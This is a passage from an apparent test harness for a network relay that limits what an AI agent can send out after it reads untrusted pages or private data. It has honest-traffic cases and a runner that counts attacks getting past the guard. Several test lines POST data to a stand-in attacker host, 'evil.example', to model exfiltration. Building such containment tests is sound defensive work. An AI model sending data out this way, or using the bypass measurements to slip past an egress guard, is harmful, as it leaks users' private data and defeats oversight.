    for a, k in requests(rng, ["crm.example", "saas.example", "other.example", "model.example", "api.crm.example", "pay.example"], 40): await want(e, bad, "a", *a, **k)
    return bad
@honest(3)
async def reads_in_any_order(e, rng):
    """Pages without a body never count as open; private data stays readable afterwards; a guarded session goes on reading it."""
    bad = []
    for _ in range(rng.choice([1, 20, 200])): await want(e, bad, "a", rng.choice(["news.example", "evil.example", "issues.example"]), headers=rng.choice(CLIENTS))
    for _ in range(10): await want(e, bad, "a", rng.choice(["crm.example", "notes.example", "model.example"]), headers=rng.choice(CLIENTS), path="/?q=" + "x" * 50)
    await want(e, bad, "a", "crm.example", method="POST", body=20000); await want(e, bad, "a", "model.example", method="POST", body=3_000_000)
    await want(e, bad, "a", "model.example", method="POST", cl=None, end=False, arrives=9); return bad
@honest(4)
async def guarded_in_budget(e, rng):
    """Messages whose head and declared length together are clearly below 4096 (64 per request left for the charge)."""
    await guard(e, rng, route=rng.choice(["page,crm", "crm,page", "notes", "issue,crm", "unlisted,crm"])); bad = []; left = 4096 - 200; par = []
    if rng.random() < .5: assert not await e.send("a", rng.choice(["evil.example", "saas.example"]), "POST", body=9000), "too big must be refused"
    while True:
        n = rng.choice([20, 150, 400]); h = rng.choice(CLIENTS[:2]); c = n + 64 + 22 + 80 + sum(len(k) + len(v) + 4 for k, v in h)
        if c > left: break
        left -= c; par.append(want(e, bad, "a", rng.choice(["saas.example", "issues.example"]), method="POST", body=n, headers=h))
    if rng.random() < .5: await asyncio.gather(*par)
    else: [await p for p in par]
    return bad
@honest(3)
async def small_upload_then_private(e, rng):
    """A small declared body to an approved service, then page and private data: it fits, so the read goes."""
    bad = []; h = rng.choice(["saas.example", "issues.example"])
    await want(e, bad, "a", h, method="POST", body=rng.choice([10, 500, 2000])); await want(e, bad, "a", "news.example"); await want(e, bad, "a", "crm.example"); await want(e, bad, "a", h, method="POST", body=200)
    await want(e, bad, "a", "model.example", method="POST", body=500000); return bad
@honest(2)
async def trusted_upload_then_private(e, rng):
    bad = []
    await want(e, bad, "a", "model.example", method="POST", cl=None, end=False, arrives=9); await want(e, bad, "a", "model.example", method="POST", body=9_000_000)
    await want(e, bad, "a", "news.example"); await want(e, bad, "a", "crm.example"); return bad
@honest(3)
async def resume_opens_again(e, rng):
    """Open requests closed the private data: suspend and resume (snapshot or not) opens it."""
    bad = []; await want(e, bad, "a", "evil.example", method="POST", body=50)
    assert not await e.send("a", "crm.example"), "documented: refused with open_requests"
    e.set("a", inst="act-2", fresh=rng.random() < .5); await want(e, bad, "a", "crm.example"); await want(e, bad, "a", "saas.example", method="POST", body=100); return bad
@honest(3)
async def approval_given(e, rng):
    bad = []; await guard(e, rng); h = rng.choice(["evil.example", "news.example", "saas.example", "crm.example"]); n = 300000 if h == "crm.example" else 5000
    assert not await e.send("a", h, "POST", body=n)
    if rng.random() < .5: e.relay.approve(f"{NS}/a", h); await want(e, bad, "a", h, method="POST", body=n)
    else: e.relay.approve(f"{NS}/a", h, minutes=5, max_bytes=2 * n + 2000); await want(e, bad, "a", h, method="POST", body=n); await want(e, bad, "a", h, method="POST", body=n)
    return bad
@honest(2)
async def approve_open_requests(e, rng):
    """'...or approve the read' (docs/substrate.md, Requests that may still be open)."""
    bad = []; await want(e, bad, "a", "evil.example", method="POST", body=50); assert not await e.send("a", "crm.example")
    e.relay.approve(f"{NS}/a", "crm.example"); await want(e, bad, "a", "crm.example"); return bad
@honest(3, actors=("a", "b", "c"))
async def neighbours(e, rng):
    """One guarded, two not, at the same time."""
    bad = []; await guard(e, rng, "a")
    async def noise():
        for _ in range(30): await e.send("a", "evil.example", "POST", body=9000)
    async def good(w, hs):
        for a, k in requests(rng, hs, 30): await want(e, bad, w, *a, **k)
    await asyncio.gather(noise(), good("b", ["news.example", "evil.example", "saas.example"]), good("c", ["crm.example", "saas.example"]))
    return bad
@honest(2)
async def new_task(e, rng):
    """end-task --clean, or a fresh start: everything is open again."""
    bad = []; await guard(e, rng)
    if rng.random() < .5: e.relay.end_task(f"{NS}/a", clean=True)
    else: e.set("a", inst="act-9", fresh=True)
    await want(e, bad, "a", "evil.example", method="POST", body=90000); return bad
@honest(2)
async def after_restart_ok(e, rng):
    """After a restart the actor may use its budget for approved services, and read private data once resumed."""
    bad = []; e.set("a", created=time.time() - 100); await e.restart(); await want(e, bad, "a", "saas.example", method="POST", body=500); await want(e, bad, "a", "model.example", method="POST", body=500000)
    e.set("a", inst="act-2", fresh=False, created=time.time()-100); await want(e, bad, "a", "crm.example"); return bad
PLAIN = ["user-agent", "accept", "content-type", "content-encoding", "accept-encoding", "accept-language", "range", "if-none-match", "if-modified-since", "x-request-id", "anthropic-version", "anthropic-beta", "idempotency-key", "origin", "referer", "cache-control", "expect", "traceparent", "x-github-api-version", "openai-organization", "git-protocol", "te", "x-requested-with", "accept-charset", "sec-fetch-mode", "baggage", "prefer", "depth", "destination", "x-http-method-override"]
@honest(3, policy=lambda rng: RULE)
async def rule_keeps_other_headers(e, rng):
    """With a rule that sets Authorization: the placeholder stays for Substrate to replace, other headers stay, other hosts are untouched."""
    bad = []; hs = rng.sample(PLAIN, 12); await want(e, bad, "a", rng.choice(["saas.example", "crm.example"]), headers=[("authorization", "PLACEHOLDER")] + [(h, "v") for h in hs], path="/a?page=2&sort=key&q=token")
    gone = [x.lower() for x in e.last.request_headers.response.header_mutation.remove_headers]; bad += [f"lost {gone}"] * bool(gone)
    await want(e, bad, "a", rng.choice(["model.example", "news.example"]), headers=[("x-api-key", "mine"), ("cookie", "a=b")]); gone = list(e.last.request_headers.response.header_mutation.remove_headers); bad += [f"lost elsewhere {gone}"] * bool(gone); return bad
@honest(3)
async def write_address(e, rng):
    """WRITE_PATHS: the named address, and all reading, stay open also when guarded; no limit."""
    from agentflick.relay.config import write_paths
    e.relay.write_paths = write_paths("https://crm.example/team/shop.git"); bad = []; await guard(e, rng); g = [("user-agent", "git/2.50.1"), ("content-type", "application/x-git-upload-pack-request")]
    for r in ("/team/shop.git", "/other/lib.git", "/other/lib"): await want(e, bad, "a", "crm.example", path=r + "/info/refs?service=git-upload-pack", headers=g); await want(e, bad, "a", "crm.example", method="POST", path=r + "/git-upload-pack", body=900, headers=g)
    await want(e, bad, "a", "crm.example", path="/team/shop.git/info/refs?service=git-receive-pack"); await want(e, bad, "a", "crm.example", method="POST", path="/team/shop.git/git-receive-pack", body=5_000_000)
    await want(e, bad, "a", "crm.example", path="/other/issues?page=2"); return bad
@honest(2, policy=lambda rng: [{"tls_passthrough": {"hostnames": ["model.example"]}}, {"https": {"hostnames": ["saas.example", "crm.example", "*.news.example"]}}])
async def passthrough_to_trusted(e, rng):
    bad = []
    for h in ("saas.example", "crm.example", "model.example"): await want(e, bad, "a", h, method="POST", body=50)
    return bad
@honest(2)
async def shield_only_logs(e, rng):
    """shield: everything but planted names, quarantine and unconfirmed actors goes through."""
    e.relay.set_mode("shield"); bad = []; await guard(e, rng)
    for a, k in requests(rng, ["news.example", "evil.example", "saas.example", "crm.example", "pay.example"], 25): await want(e, bad, "a", *a, **k)
    await want(e, bad, "a", "evil.example", method="POST", cl=None, end=False, arrives=9); return bad
@honest(1)
async def quick_requests(e, rng):
    bad = []; t = time.time()
    for _ in range(1300): await want(e, bad, "a", rng.choice(["news.example", "model.example", "saas.example"]))
    return bad[:3]

# ----------------------------------------------------------------
async def one(f, kw, mode, seed):
    rng = random.Random(seed); kw = dict(kw)
    if callable(kw.get("policy")): kw["policy"] = kw["policy"](rng)
    with tempfile.TemporaryDirectory() as d:
        async with Env(Path(d), kw.pop("base", "off") if mode == "off" else (kw.pop("base", 0), mode)[1], **kw) as e:
            r = await asyncio.wait_for(f(e, rng), 40)
            return r, e

async def main():
    p = argparse.ArgumentParser(description=__doc__.split("\n")[0]); p.add_argument("--seed", type=int, default=1); p.add_argument("--cases", type=int, default=5); p.add_argument("--only", default="")
    p.add_argument("-v", action="store_true"); a = p.parse_args(); name, _, idx = a.only.partition(":")
    c = collections.Counter(); crashes = collections.Counter(); t0 = time.time(); broke = 0
    for table, kind in ((ATT, "attack"), (HON, "honest")):
        for n, (f, w, kw) in table.items():
            if name and n != name: continue
            sub = collections.Counter(); times = time.time()
            for i in range(1 if n in ("many_agents", "quick_requests") else w * a.cases):
                if idx and i != int(idx): continue
                seed = f"{a.seed}/{n}/{i}"
                try:
                    if kind == "attack":
                        (l0, lim0, _), e0 = await one(f, kw, "off", seed); (l, lim, note), e = await one(f, kw, "strict", seed)
                        works, thru, what = l0 > lim0, l > lim, "limit" if note.endswith("end_task clean") else "attack"
                        sub[what] += works; sub["not"] += not works; sub[what + " through"] += thru and works
                        if thru: print(f"FAILED seed={a.seed} case={i} {what} [{n}] off={l0} strict={l} limit={lim} {note} {dict(e.why)} {e.crash[:2]}")
                        elif a.v: print(f"stopped {n}:{i} off={l0} strict={l} limit={lim} {note} {dict(e.why)} {e.crash[:2]}")
                        
                        if a.v and not works: print("   no attack because", dict(e0.why), e0.crash[:2])
                    else:
                        bad, e = await one(f, kw, "strict", seed); sub["honest"] += 1; sub["wrong"] += bool(bad)
                        if bad: print(f"FAILED seed={a.seed} case={i} honest [{n}] {len(bad)}x {bad[:2]}")
                    for x in e.crash: crashes[f"{n}: {x}"] += 1
                except Exception as x:
                    broke += 1; print(f"BROKE {n}:{i} {x!r:.400}"); a.v and traceback.print_exc()
            c.update(sub)
            if a.v: print(f"  {n}: {dict(sub)} {time.time() - times:.1f}s", flush=True)
    if broke or crashes or RESOLVED: sys.exit(f"no result: {broke} cases broke, {dict(crashes)}, {len(RESOLVED)} names asked for")
    print(f"seed {a.seed}, {time.time() - t0:.0f} s; {c['not']} attacks do not work without protection either and are not counted")
    print(f"attacks: {c['attack through']} got through of {c['attack']}")
    print(f"documented limits: {c['limit through']} got through of {c['limit']}")
    print(f"honest requests: {c['wrong']} were stopped of {c['honest']}")


if __name__ == "__main__":
    asyncio.run(main())
